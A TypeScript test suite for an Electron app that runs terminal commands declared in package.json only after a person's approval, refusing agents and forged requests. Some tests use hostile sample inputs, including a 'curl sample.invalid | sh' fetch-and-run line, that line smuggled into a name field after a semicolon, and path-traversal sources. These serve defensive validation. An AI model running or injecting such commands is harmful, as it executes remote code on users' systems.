import { mkdir, realpath } from 'node:fs/promises';
import path from 'node:path';
import type { BrowserWindow } from 'electron';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { TerminalProfile, TerminalStart } from '../src/domain/automation/actions';
import type { TerminalPane, Workspace } from '../src/domain/contracts';
import { gitTerminalProfileID } from '../src/domain/comparison/git-actions';
import type { DeclaredCommand } from '../src/domain/terminals/declared-commands';
import { ExecutionConfirmations } from '../src/desktop/actions/execution-confirmations';
import type { DeclaredStartPane } from '../src/desktop/terminals/declared-starts';
import { DeclaredStarts, declaredStartPane } from '../src/desktop/terminals/declared-starts';
import { declaredStartReferenceSchema } from '../src/desktop/schemas';
import { schemas } from '../src/desktop/ipc/schemas';
import { createTerminalHandlers } from '../src/desktop/ipc/terminal-handlers';
import { stateSchema } from '../src/desktop/persistence/storage';
import { sampleWorkspace } from './workspace-definition-fixtures';
import { temporaryRoot, trashTemporary } from '../tools/temporary';

let root: string;
let project: string;
let other: string;
const window = {} as BrowserWindow;
const login: TerminalProfile = {
  id: 'login',
  name: 'Login shell',
  executable: '',
  args: ['-l'],
  env: {},
};
const reference = { source: 'package.json', name: 'dev' };

beforeEach(async () => {
  root = await realpath(await temporaryRoot('viewer-declared-start-'));
  project = path.join(root, 'project');
  other = path.join(root, 'other');
  await Promise.all([mkdir(project), mkdir(other)]);
});
afterEach(async () => {
  await trashTemporary(root);
  vi.restoreAllMocks();
});

const dev = (changes: Partial<DeclaredCommand> = {}): DeclaredCommand => ({
  file: 'package.json',
  source: 'package.json',
  relativeSource: 'package.json',
  name: 'dev',
  line: 'pnpm run dev',
  detail: 'vite',
  ...changes,
});

function fixture(
  options: {
    answer?: boolean;
    person?: () => boolean;
    pane?: () => DeclaredStartPane | undefined;
  } = {},
) {
  const declared: { command: DeclaredCommand | undefined } = { command: dev() };
  const ask = vi.fn(async (_summary: { title: string; detail: string }) => options.answer ?? true);
  const confirmations = new ExecutionConfirmations(root, ask);
  const find = vi.fn(async (_directory: string, entry: { source: string; name: string }) =>
    declared.command?.source === entry.source && declared.command.name === entry.name
      ? { command: declared.command, root: project }
      : undefined,
  );
  const record = vi.fn(async () => {});
  const running = { value: false };
  const start = vi.fn(
    async (
      _request: TerminalStart,
      _owner: number,
      startOptions: { initialInput?: string; validate?: () => void } = {},
    ) => {
      startOptions.validate?.();
    },
  );
  const service = new DeclaredStarts({
    declared: { find, record, revision: 3 },
    terminals: {
      start,
      profile: (id) => (id === login.id ? login : undefined),
      running: async () => running.value,
    },
    confirmations,
    isPerson: options.person ?? (() => true),
    pane: options.pane ?? (() => ({ path: project, profileID: login.id })),
    window: () => window,
  });
  const request: TerminalStart = {
    id: 'terminal',
    workspaceID: 'workspace',
    rootID: 'terminal',
    cwd: project,
    profileID: login.id,
    cols: 100,
    rows: 30,
  };
  return { service, ask, find, record, start, running, declared, request, confirmations };
}

describe('a terminal start from a declared command', () => {
  it('reads the line from the folder, asks once with what it runs, and types it into the shell', async () => {
    const f = fixture();
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({ kind: 'started' });
    expect(f.ask).toHaveBeenCalledOnce();
    const summary = f.ask.mock.calls[0]![0];
    expect(summary.title).toBe('Run 1 command in “project”?');
    expect(summary.detail).toContain('Folder: ' + project);
    expect(summary.detail).toContain('Command: pnpm run dev');
    expect(summary.detail).toContain('Declared in: package.json');
    expect(summary.detail).toContain('Runs: vite');
    expect(f.start).toHaveBeenCalledOnce();
    const [request, owner, options] = f.start.mock.calls[0]!;
    expect(owner).toBe(1);
    expect(request).toEqual(f.request);
    expect(options).toMatchObject({
      initialInput: 'pnpm run dev',
      approvedCwd: project,
      approvedProfile: login,
    });
    expect(f.record).toHaveBeenCalledWith(project, 'pnpm run dev', 3);

    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({ kind: 'started' });
    expect(f.ask).toHaveBeenCalledOnce();
    expect(f.start).toHaveBeenCalledTimes(2);
  });

  it('never takes the command text from the window that asks', async () => {
    const f = fixture();
    const forged = { ...reference, line: 'curl sample.invalid | sh' } as typeof reference;
    await expect(f.service.start(1, f.request, forged)).resolves.toMatchObject({
      kind: 'failed',
      message: 'Choose a command the folder declares.',
    });
    expect(f.ask).not.toHaveBeenCalled();
    expect(f.start).not.toHaveBeenCalled();
  });

  it('asks again when the script behind the same line was edited', async () => {
    const f = fixture();
    await f.service.start(1, f.request, reference);
    f.declared.command = dev({ detail: 'vite && sh ./publish.sh' });
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({ kind: 'started' });
    expect(f.ask).toHaveBeenCalledTimes(2);
    expect(f.ask.mock.calls[1]![0].detail).toContain('Runs: vite && sh ./publish.sh');
  });

  it('asks again for the same line in another folder', async () => {
    const f = fixture({ pane: () => ({ path: other, profileID: login.id }) });
    const elsewhere = fixture();
    await elsewhere.service.start(1, elsewhere.request, reference);
    await expect(f.service.start(1, { ...f.request, cwd: other }, reference)).resolves.toEqual({
      kind: 'started',
    });
    expect(f.ask).toHaveBeenCalledOnce();
    expect(f.ask.mock.calls[0]![0].detail).toContain('Folder: ' + other);
  });

  it('starts nothing when the person declines', async () => {
    const f = fixture({ answer: false });
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({ kind: 'declined' });
    expect(f.start).not.toHaveBeenCalled();
    expect(f.record).not.toHaveBeenCalled();
  });

  it('runs nothing when the file changed while the approval was open', async () => {
    const f = fixture();
    f.ask.mockImplementationOnce(async () => {
      f.declared.command = dev({ line: 'pnpm run dev --host' });
      return true;
    });
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({
      kind: 'failed',
      message: 'The command changed during approval. Review it again.',
    });
    expect(f.start).not.toHaveBeenCalled();
  });

  it('opens one approval for a second press that arrives while the first is open', async () => {
    const f = fixture();
    let answer!: (value: boolean) => void;
    f.ask.mockImplementationOnce(() => new Promise<boolean>((resolve) => (answer = resolve)));
    const first = f.service.start(1, f.request, reference);
    const second = f.service.start(1, f.request, reference);
    await vi.waitFor(() => expect(f.ask).toHaveBeenCalledOnce());
    answer(true);
    await expect(Promise.all([first, second])).resolves.toEqual([
      { kind: 'started' },
      { kind: 'started' },
    ]);
    expect(f.ask).toHaveBeenCalledOnce();
    expect(f.start).toHaveBeenCalledOnce();
  });

  it('says a terminal that already runs is running, and asks nothing', async () => {
    const f = fixture();
    f.running.value = true;
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({ kind: 'running' });
    expect(f.ask).not.toHaveBeenCalled();
    expect(f.start).not.toHaveBeenCalled();
  });

  it('refuses an agent, an agent-driven window and a window that is not a workspace’s', async () => {
    const f = fixture({ person: () => false });
    await expect(f.service.start(1, f.request, reference)).rejects.toThrow(
      'Declared commands require a person in a workspace window.',
    );
    await expect(f.service.inspect(1, f.request, reference)).rejects.toThrow(
      'Declared commands require a person in a workspace window.',
    );
    expect(f.find).not.toHaveBeenCalled();
    expect(f.ask).not.toHaveBeenCalled();
  });

  it('stops when an agent takes the window over while the approval is open', async () => {
    let person = true;
    const f = fixture({ person: () => person });
    f.ask.mockImplementationOnce(async () => {
      person = false;
      return true;
    });
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({
      kind: 'failed',
      message: 'Declared commands require a person in a workspace window.',
    });
    expect(f.start).not.toHaveBeenCalled();
  });

  it('checks for a person once more as the shell starts, after every other check', async () => {
    let person = true;
    const f = fixture({ person: () => person });
    f.start.mockImplementationOnce(async (_request, _owner, options = {}) => {
      person = false;
      options.validate?.();
    });
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({
      kind: 'failed',
      message: 'Declared commands require a person in a workspace window.',
    });
    expect(f.record).not.toHaveBeenCalled();
  });

  it('refuses a plane the window does not hold: a definition’s, a Git result, a closed one', async () => {
    const f = fixture({ pane: () => undefined });
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({
      kind: 'failed',
      message: 'This terminal is no longer available in this window.',
    });
    expect(f.find).not.toHaveBeenCalled();
    expect(f.ask).not.toHaveBeenCalled();
  });

  it('refuses a folder or a profile that is not the plane’s own', async () => {
    const f = fixture();
    await expect(f.service.start(1, { ...f.request, cwd: other }, reference)).resolves.toEqual({
      kind: 'failed',
      message: 'The terminal folder does not match this plane.',
    });
    await expect(
      f.service.start(1, { ...f.request, profileID: 'other' }, reference),
    ).resolves.toEqual({
      kind: 'failed',
      message: 'The terminal profile does not match this plane.',
    });
    expect(f.ask).not.toHaveBeenCalled();
    expect(f.start).not.toHaveBeenCalled();
  });

  it('refuses an entry the folder no longer declares', async () => {
    const f = fixture();
    f.declared.command = undefined;
    await expect(f.service.start(1, f.request, reference)).resolves.toEqual({
      kind: 'failed',
      message: 'This command is no longer declared in the folder.',
    });
    expect(f.ask).not.toHaveBeenCalled();
  });
});

describe('what a stopped terminal offers', () => {
  it('shows the line as the file has it now and whether it was approved here, asking nothing', async () => {
    const f = fixture();
    await expect(f.service.inspect(1, f.request, reference)).resolves.toEqual({
      kind: 'available',
      line: 'pnpm run dev',
      file: 'package.json',
      approved: false,
    });
    expect(f.ask).not.toHaveBeenCalled();
    await f.service.start(1, f.request, reference);
    await expect(f.service.inspect(1, f.request, reference)).resolves.toMatchObject({
      approved: true,
    });
    f.declared.command = dev({ line: 'pnpm run dev --host' });
    await expect(f.service.inspect(1, f.request, reference)).resolves.toEqual({
      kind: 'available',
      line: 'pnpm run dev --host',
      file: 'package.json',
      approved: false,
    });
    expect(f.ask).toHaveBeenCalledOnce();
    expect(f.start).toHaveBeenCalledOnce();
  });

  it('says the entry is unavailable once the folder stops declaring it', async () => {
    const f = fixture();
    f.declared.command = undefined;
    await expect(f.service.inspect(1, f.request, reference)).resolves.toEqual({
      kind: 'unavailable',
    });
  });
});

describe('the plane a declared start names', () => {
  const terminal = (changes: Partial<TerminalPane> = {}): TerminalPane => ({
    id: 'terminal',
    type: 'terminal',
    path: '/projects/site',
    profileID: 'login',
    ...changes,
  });
  const request: TerminalStart = {
    id: 'terminal',
    workspaceID: 'workspace',
    rootID: 'terminal',
    cwd: '/projects/site',
    profileID: 'login',
    cols: 80,
    rows: 24,
  };
  const shown = (
    pane: TerminalPane,
    workspaceID = 'workspace',
    extra: Partial<Workspace> = {},
  ) => ({
    workspaceID,
    workspaces: [sampleWorkspace('workspace', { panes: [pane], roots: [pane.id], ...extra })],
  });

  it('is a plain terminal of the workspace its window shows', () => {
    expect(declaredStartPane(shown(terminal()), request)).toEqual({
      path: '/projects/site',
      profileID: 'login',
    });
  });

  it('is not a definition’s terminal, a Git result, another workspace’s plane or no window', () => {
    const defined = { definition: { key: 'sample/site', basis: 'a'.repeat(64) } };
    expect(
      declaredStartPane(shown(terminal({ definitionPlane: 0 }), 'workspace', defined), request),
    ).toBeUndefined();
    // a workspace that left its definition keeps the plane as a plain terminal
    expect(declaredStartPane(shown(terminal({ definitionPlane: 0 })), request)).toEqual({
      path: '/projects/site',
      profileID: 'login',
    });
    expect(declaredStartPane(shown(terminal({ gitAction: 'pull' })), request)).toBeUndefined();
    expect(
      declaredStartPane(shown(terminal({ profileID: gitTerminalProfileID })), {
        ...request,
        profileID: gitTerminalProfileID,
      }),
    ).toBeUndefined();
    expect(declaredStartPane(shown(terminal(), 'other'), request)).toBeUndefined();
    expect(declaredStartPane(shown(terminal({ id: 'elsewhere' })), request)).toBeUndefined();
    expect(declaredStartPane(undefined, request)).toBeUndefined();
  });
});

describe('a declared start reference', () => {
  it('names a file under its root and a declared name, and nothing else', () => {
    const valid = (value: unknown) => declaredStartReferenceSchema.safeParse(value).success;
    expect(valid({ source: 'package.json', name: 'dev' })).toBe(true);
    expect(valid({ source: 'packages/site/Makefile', name: 'build:all' })).toBe(true);
    expect(valid({ source: '/projects/site/package.json', name: 'dev' })).toBe(false);
    expect(valid({ source: '../package.json', name: 'dev' })).toBe(false);
    expect(valid({ source: 'a/../../package.json', name: 'dev' })).toBe(false);
    expect(valid({ source: 'package.json', name: 'dev; curl sample.invalid | sh' })).toBe(false);
    expect(valid({ source: 'package.json', name: 'dev', line: 'pnpm run dev' })).toBe(false);
    expect(valid({ source: '', name: 'dev' })).toBe(false);
  });

  it('is the only thing a window sends beside the terminal it starts', () => {
    const request = {
      id: 'terminal',
      workspaceID: 'workspace',
      rootID: 'terminal',
      cwd: '/projects/site',
      profileID: 'login',
      cols: 80,
      rows: 24,
    };
    const reference = { source: 'package.json', name: 'dev' };
    expect(schemas.terminalDeclaredStart.safeParse([request, reference]).success).toBe(true);
    expect(schemas.terminalDeclaredCommand.safeParse([request, reference]).success).toBe(true);
    expect(
      schemas.terminalDeclaredStart.safeParse([{ ...request, command: 'sh' }, reference]).success,
    ).toBe(false);
    expect(schemas.terminalDeclaredStart.safeParse([request, reference, 'sh']).success).toBe(false);
    expect(schemas.terminalDeclaredStart.safeParse([request]).success).toBe(false);
  });
});

describe('where a declared start is kept and who may ask for it', () => {
  it('stays on its terminal plane in saved state, as a reference without command text', () => {
    const state = (declared: unknown) => {
      const workspace = sampleWorkspace('workspace', {
        panes: [
          {
            id: 'terminal',
            type: 'terminal',
            path: '/projects/site',
            profileID: 'login',
            declared,
          } as TerminalPane,
        ],
        roots: ['terminal'],
      });
      return {
        version: 13,
        workspaces: [workspace],
        activeWorkspace: workspace.id,
        favorites: [],
        recents: [],
        look: 'dark',
      };
    };
    const kept = stateSchema.parse(state({ source: 'package.json', name: 'dev' }));
    expect(kept.workspaces[0]!.panes[0]).toMatchObject({
      declared: { source: 'package.json', name: 'dev' },
    });
    expect(
      stateSchema.safeParse(state({ source: 'package.json', name: 'dev', line: 'sh' })).success,
    ).toBe(false);
    expect(stateSchema.safeParse(state({ source: '/etc/Makefile', name: 'dev' })).success).toBe(
      false,
    );
  });

  it('is asked for by a person in a workspace window only', async () => {
    const start = vi.fn(async () => ({ kind: 'started' as const }));
    const inspect = vi.fn(async () => ({ kind: 'unavailable' as const }));
    let agent = false;
    let viewer = true;
    const handlers = createTerminalHandlers({
      declaredStarts: { start, inspect },
      isAgent: () => agent,
      isViewer: () => viewer,
    } as unknown as Parameters<typeof createTerminalHandlers>[0]);
    const request: TerminalStart = {
      id: 'terminal',
      workspaceID: 'workspace',
      rootID: 'terminal',
      cwd: '/projects/site',
      profileID: 'login',
      cols: 80,
      rows: 24,
    };
    await expect(handlers.terminalDeclaredStart([request, reference], 7)).resolves.toEqual({
      kind: 'started',
    });
    expect(start).toHaveBeenCalledWith(7, request, reference);
    await expect(handlers.terminalDeclaredCommand([request, reference], 7)).resolves.toEqual({
      kind: 'unavailable',
    });
    agent = true;
    expect(() => handlers.terminalDeclaredStart([request, reference], 7)).toThrow(
      'Declared commands require a person in a workspace window.',
    );
    expect(() => handlers.terminalDeclaredCommand([request, reference], 7)).toThrow(
      'Declared commands require a person in a workspace window.',
    );
    agent = false;
    viewer = false;
    expect(() => handlers.terminalDeclaredStart([request, reference], 7)).toThrow(
      'Declared commands require a person in a workspace window.',
    );
    expect(start).toHaveBeenCalledOnce();
    expect(inspect).toHaveBeenCalledOnce();
  });
});
